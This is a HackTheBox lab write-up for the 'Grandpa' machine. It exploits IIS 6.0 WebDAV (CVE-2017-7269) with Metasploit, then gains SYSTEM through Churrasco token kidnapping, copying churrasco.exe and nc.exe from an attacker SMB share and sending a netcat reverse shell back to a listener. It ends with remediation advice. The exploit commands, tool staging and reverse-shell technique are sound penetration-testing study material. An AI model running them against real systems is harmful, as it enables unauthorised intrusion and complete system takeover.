# Grandpa — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.95.233 | **Attacker IP:** 10.10.15.130

## Machine info

![Grandpa machine card](images/01-machine-card.png)

## Summary

**Grandpa** is a HackTheBox machine built around a legacy IIS 6.0 WebDAV buffer overflow, paired with a Windows token impersonation flaw that escalates the resulting foothold directly to SYSTEM.

**Attack chain:** WebDAV Remote Code Execution → NETWORK SERVICE → SeImpersonatePrivilege Abuse via Churrasco → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.95.233

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
|_http-server-header: Microsoft-IIS/6.0
| http-methods: 
|_  Potentially risky methods: TRACE COPY PROPFIND SEARCH LOCK UNLOCK DELETE PUT MOVE MKCOL PROPPATCH
|_http-title: Under Construction
| http-webdav-scan: 
|   WebDAV type: Unknown
|   Server Type: Microsoft-IIS/6.0
|   Server Date: Tue, 15 Dec 2026 14:12:16 GMT
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, COPY, PROPFIND, SEARCH, LOCK, UNLOCK
|_  Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan found IIS 6.0 on port 80 with WebDAV enabled, a version vulnerable to the `ScStoragePathFromUrl` buffer overflow, CVE-2017-7269.

Browsing to port 80 confirmed the default IIS 6.0 landing page.

![IIS default page](images/02-iis-default-page.png)

## 2. Remote Code Execution via WebDAV

The `iis_webdav_scstoragepathfromurl` module was selected and configured against the target:

```
msf > use exploit/windows/iis/iis_webdav_scstoragepathfromurl
msf exploit(windows/iis/iis_webdav_scstoragepathfromurl) > set rhosts 10.129.95.233
msf exploit(windows/iis/iis_webdav_scstoragepathfromurl) > set lhost 10.10.15.130
```

Running the exploit returned a Meterpreter session:

![Meterpreter session opened via WebDAV](images/03-webdav-exploit.png)

Dropping to a native shell landed inside the WebDAV handler's own working directory.

```
meterpreter > shell
[-] Failed to spawn shell with thread impersonation. Retrying without it.
Process 3276 created.
Channel 2 created.
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.

c:\windows\system32\inetsrv>
```

## 3. Privilege Escalation via Churrasco

The `NETWORK SERVICE` session held `SeImpersonatePrivilege` enabled, a condition abusable with `Churrasco`, a Token Kidnapping tool for CVE-2008-1436 that steals a SYSTEM impersonation token from another process in the same logon session.

A working directory was created to stage the tools.

```
C:\>mkdir Temp
```

`churrasco.exe` and `nc.exe` were delivered to the target over an `impacket-smbserver` share.

```
impacket-smbserver share . -smb2support
```

`churrasco.exe` was copied to the target first.

```
C:\Temp>copy \\10.10.15.130\share\churrasco.exe C:\Temp\churrasco.exe
        1 file(s) copied.
```

`nc.exe` was copied next.

```
C:\Temp>copy \\10.10.15.130\share\nc.exe C:\Temp\nc.exe
        1 file(s) copied.
```

With both files in place, `churrasco.exe` was run to spawn `nc.exe` under a stolen SYSTEM token, connecting back to a listener on port 5555.

![Token Kidnapping via Churrasco](images/04-churrasco-token-kidnapping.png)

![SYSTEM shell via nc listener](images/05-system-shell.png)

SYSTEM privileges were confirmed directly:

```
C:\WINDOWS\TEMP>whoami
nt authority\system
```

Both target files were present directly on the desktops of `Harry` and `Administrator`.

![User target file](images/06-user-flag.png)

![Root target file](images/07-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| IIS 6.0 WebDAV exposed a stack buffer overflow in `ScStoragePathFromUrl`, CVE-2017-7269, reachable without authentication | Disable WebDAV, retire the unsupported Windows Server 2003 / IIS 6.0 stack, or apply the vendor patch for CVE-2017-7269 |
| The IIS worker process ran with `SeImpersonatePrivilege`, letting `Churrasco` steal a SYSTEM impersonation token from another process in the same session | Run service accounts with least privilege and apply the service-hardening mitigations that closed Token Kidnapping on later Windows versions |
